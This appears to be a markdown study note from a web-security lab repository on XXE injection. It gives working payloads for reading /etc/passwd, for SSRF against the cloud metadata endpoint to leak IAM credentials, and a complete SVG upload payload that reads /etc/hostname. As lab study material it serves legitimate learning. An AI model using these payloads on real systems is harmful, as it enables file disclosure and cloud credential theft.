# XXE injection

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Exploiting XXE using external entities to retrieve files | `POST /product/stock`, XML body, `productId` | Define `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and put `&xxe;` in `<productId>` | Parser resolves the external entity and echoes it back (here inside the "Invalid product ID:" error), leaking the file |
| Exploiting XXE to perform SSRF attacks | `POST /product/stock`, XML `productId` | `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">` then `&xxe;` | Parser fetches the URL server-side; point it at the cloud metadata endpoint to leak IAM credentials |
| Exploiting XXE via image file upload | avatar upload, `.svg` file | SVG with `<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>` and `<text>&xxe;</text>`; upload then view the avatar | SVG is XML; the server renders it and the entity's file content appears as text in the image |

## Notes

- Change the Content-Type to `application/xml` if needed; inject the DOCTYPE before the root element.
- File read goes wherever the entity value is reflected (error message or page). No reflection -> go blind (OOB / external DTD / error-based).
- Also try XXE via SVG/Office file upload, and SSRF by pointing the entity at an internal URL (e.g. cloud metadata).

## Exploit scripts (verbatim)

### XXE via SVG image upload (reads /etc/hostname)
Upload as the avatar, Content-Type `image/svg+xml`, then view the avatar.
```xml
<?xml version="1.0" standalone="yes"?><!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]><svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"><text font-size="16" x="0" y="16">&xxe;</text></svg>
```
